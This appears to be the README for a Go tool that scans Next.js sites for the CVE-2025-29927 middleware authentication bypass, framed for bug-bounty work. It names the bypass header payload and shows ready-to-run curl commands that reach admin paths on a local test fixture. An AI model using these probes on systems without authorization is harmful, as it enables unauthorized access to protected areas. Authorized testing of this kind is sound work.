# SkipMiddleware - Bypass Next.js Middleware via Subrequest Header

A small Go CLI that probes Next.js URLs for the `x-middleware-subrequest`
authentication bypass (CVE-2025-29927) and emits a copy-paste curl per
confirmed bypass so you can paste straight into a bug-bounty report.

![Go](https://img.shields.io/badge/go-1.24-00ADD8)
![License](https://img.shields.io/badge/license-MIT-blue)
![Status](https://img.shields.io/badge/status-active-success)

## Overview

Next.js middleware short-circuits on a self-set request header — set
`x-middleware-subrequest` to one of the known payload values and middleware
auth checks are skipped entirely on vulnerable versions. The fix landed in
patched 12.x / 13.x / 14.x / 15.x releases, but unpatched deployments are
still common in the wild.

This tool wraps the manual probe in something repeatable. Pipe it a list of
candidate admin URLs, it tries four header payloads, and the URLs that flip
from `403` (or a redirect to `/login`) to `200` come out as ready-to-run
curls. Pure stdout for the actionable results, animated progress bar on
stderr so the run feels alive without polluting pipes.

It probes only what you hand it. There is no crawler, no enumeration, no
recon. The expensive bit (figuring out *which* URL to try) stays with the
hunter; the cheap bit (probing the same four header values without typos)
moves into the binary.

## Features

- Probes four `x-middleware-subrequest` payload variants per URL.
- Confirms a bypass only when the baseline blocks (`401`/`403`/`3xx → /login`)
  and the variant returns a non-empty `2xx` body.
- Emits a working curl per confirmed bypass on stdout, suitable for `tee`
  and pipe-to-clipboard workflows.
- Live progress bar on stderr; honors `NO_COLOR`, `CI`, and non-TTY runs.
- Optional `--emit json` writes a structured result file alongside the
  actionable curls.
- Single static binary — drops onto an engagement VPS with no runtime.

## Installation

```bash
git clone https://github.com/daniyalnasir-root/SkipMiddleware.git
cd SkipMiddleware
go build -o skipmiddleware
```

Or with the Go toolchain directly:

```bash
go install github.com/daniyalnasir-root/SkipMiddleware@latest
```

## Usage

```bash
# Pipe URLs from stdin
printf '%s\n' \
  https://target.example.com/admin \
  https://target.example.com/admin/users \
  | ./skipmiddleware

# Or pass a file
./skipmiddleware --file urls.txt --threads 8

# Keep a JSON artifact next to the actionable curls
./skipmiddleware --file urls.txt --emit json
```

The fixture under `examples/fixtures/vulnerable_next.py` mimics CVE-2025-29927
and is the safest target while you test the binary.

## Command Line Options

```
Required:
  --file PATH                URL list, one per line (or read from stdin)

Optional:
  --threads N                Concurrent probes (default 8)
  --timeout DURATION         Per-request timeout (default 10s)
  --emit FORMAT              Extra artifact: 'json' (default off)
  --insecure                 Skip TLS verification
  --ua STRING                User-Agent header (default SkipMiddleware/0.1)
  --no-color                 Force-disable ANSI color (also honors NO_COLOR)
  -h, --help                 Show help and exit
```

## Output Example

```
$ ./skipmiddleware --file urls.txt --threads 4

# stderr, animated progress bar (snapshots at 16% / 41% / 70% / 100%):
[████····················]  16% (2/10)
[██████████··············]  41% (4/10)
[█████████████████·······]  70% (7/10)
[████████████████████████] 100% (10/10)

# stdout, actionable bypass curls:
curl -i -H 'x-middleware-subrequest: middleware' "http://127.0.0.1:8765/admin"
curl -i -H 'x-middleware-subrequest: middleware' "http://127.0.0.1:8765/admin/users"
curl -i -H 'x-middleware-subrequest: middleware' "http://127.0.0.1:8765/admin/billing"
curl -i -H 'x-middleware-subrequest: middleware' "http://127.0.0.1:8765/admin/settings"

# probed=10 confirmed=8 skipped=2
```

A real-time run against a 4-URL list completes in well under a second; the
bar renders as an animated update on a TTY.

## Legal Disclaimer

This tool is for authorized security testing and educational use only.
Run it only against systems you own or have explicit written permission to test.
The author accepts no liability for misuse. Unauthorized use may violate
local, state, or federal law.

## About the Author

Daniyal Nasir is a **Cybersecurity Consultant** and **Bug Bounty Hunter**
working as a **VAPT Consultant** for Fortune 500 clients and global SaaS
platforms; engagement portfolio spans **Asia**, **Europe**, **North America**,
and **Latin America**. Day-to-day work covers **Web Application Penetration
Testing**, **API Security Testing**, **Mobile Application Pentesting**,
**Cloud Penetration Testing**, **Source Code Review**, and **Authentication
Bypass Research** under **Responsible Vulnerability Disclosure** and private
**Bug Bounty Programs**. Holds **OSCP**, **CPENT**, **LPT (Master)**, **CEH**,
and **CASP+**.

* LinkedIn: https://www.linkedin.com/in/daniyalnasir
* Website:  https://www.daniyalnasir.com

## License

MIT. See LICENSE.
